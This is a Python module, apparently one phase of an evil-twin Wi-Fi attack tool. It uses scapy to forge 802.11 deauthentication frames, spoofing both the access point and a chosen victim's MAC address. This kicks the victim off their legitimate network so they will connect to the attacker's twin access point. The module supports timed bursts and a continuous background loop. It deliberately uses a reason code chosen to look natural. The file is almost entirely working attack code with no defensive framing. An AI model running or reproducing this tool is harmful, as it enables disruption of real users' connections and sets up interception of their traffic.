"""
attack.py — Phase 5: targeted disconnection via spoofed deauthentication.

802.11 management frames (deauth, disassoc) are unauthenticated in pre-802.11w
networks: anyone with monitor-mode injection can forge a deauth from an AP to
a station (or vice versa). Sending a stream of these to a specific victim MAC
kicks them off the legitimate network while leaving every other client alone.

We send two flavours per pulse so the kick sticks:
  - AP -> STA  (addr2 spoofed = BSSID): tells the victim "you're deauthed"
  - STA -> AP  (addr2 spoofed = victim): tells the AP "I'm leaving"

This module requires the interface to be in monitor mode. With a single-adapter
setup we run the deauth as a burst BEFORE bringing up the evil twin — once the
victim is kicked off the real AP they'll search for networks and find our twin.
"""

import logging
import threading
import time
from typing import Optional

from scapy.all import Dot11, Dot11Deauth, RadioTap, sendp

from client import Client
from network import Network
from setup import InterfaceManager

log = logging.getLogger("scanner")

# Reason 7 = "Class 3 frame received from nonassociated station" — common,
# innocuous-looking deauth reason; matches what hostapd/clients send naturally.
_DEAUTH_REASON = 7


class Deauthenticator:
    """Sends spoofed deauth frames targeting one victim of one AP.

    Two modes:
      - burst(): blocking, sends for `burst_seconds` then returns. Used in
        single-adapter mode before the evil twin comes up.
      - start()/stop() (or context-manager): runs continuously in a daemon
        thread until stopped. For two-adapter mode where one adapter stays
        in monitor while the other runs the AP.
    """

    def __init__(
        self,
        interface_mgr: InterfaceManager,
        target: Network,
        victim: Client,
        rate_pps: int = 10,
        burst_seconds: int = 5,
    ):
        self.interface_mgr = interface_mgr
        self.target = target
        self.victim = victim
        self.rate_pps = rate_pps
        self.burst_seconds = burst_seconds
        self._stop = threading.Event()
        self._thread: Optional[threading.Thread] = None

    # --- packet construction ---------------------------------------------------

    def _build_packets(self) -> list:
        """Build the two spoofed deauth frames we'll spam."""
        # AP -> client: kicks victim off the AP from the AP's perspective.
        ap_to_client = (
            RadioTap()
            / Dot11(
                type=0, subtype=12,           # 0 = mgmt, 12 = deauth
                addr1=self.victim.mac,        # receiver: the victim
                addr2=self.target.bssid,      # transmitter: spoofed as AP
                addr3=self.target.bssid,      # BSSID
            )
            / Dot11Deauth(reason=_DEAUTH_REASON)
        )
        # Client -> AP: tells the AP the client is leaving; clears state on AP.
        client_to_ap = (
            RadioTap()
            / Dot11(
                type=0, subtype=12,
                addr1=self.target.bssid,      # receiver: the AP
                addr2=self.victim.mac,        # transmitter: spoofed as victim
                addr3=self.target.bssid,
            )
            / Dot11Deauth(reason=_DEAUTH_REASON)
        )
        return [ap_to_client, client_to_ap]

    # --- one-shot burst (single-adapter mode) ---------------------------------

    def burst(self) -> int:
        """Send deauth pairs for `burst_seconds`. Returns total frame count."""
        packets = self._build_packets()
        interval = 1.0 / self.rate_pps
        end_time = time.time() + self.burst_seconds

        log.debug(
            f"deauth burst: {self.burst_seconds}s @ {self.rate_pps}pps "
            f"victim={self.victim.mac} bssid={self.target.bssid}"
        )

        count = 0
        # Lock to the target's channel before injecting — frames sent on the
        # wrong channel won't reach the victim.
        self.interface_mgr.set_channel(self.target.channel)

        while time.time() < end_time and not self._stop.is_set():
            sendp(packets, iface=self.interface_mgr.interface, verbose=False)
            count += len(packets)
            time.sleep(interval)

        log.debug(f"deauth burst complete: {count} frames sent")
        return count

    # --- continuous loop (two-adapter mode) -----------------------------------

    def start(self) -> None:
        """Begin continuous deauth in a daemon thread."""
        if self._thread is not None:
            raise RuntimeError("Deauthenticator already running")
        self._stop.clear()
        self.interface_mgr.set_channel(self.target.channel)
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()
        log.info(f"Continuous deauth on {self.victim.mac} started")

    def stop(self) -> None:
        self._stop.set()
        self._thread = None
        log.info("Continuous deauth stopped")

    def _loop(self) -> None:
        packets = self._build_packets()
        interval = 1.0 / self.rate_pps
        while not self._stop.is_set():
            sendp(packets, iface=self.interface_mgr.interface, verbose=False)
            time.sleep(interval)

    def __enter__(self) -> "Deauthenticator":
        self.start()
        return self

    def __exit__(self, exc_type, exc_val, exc_tb) -> None:
        self.stop()
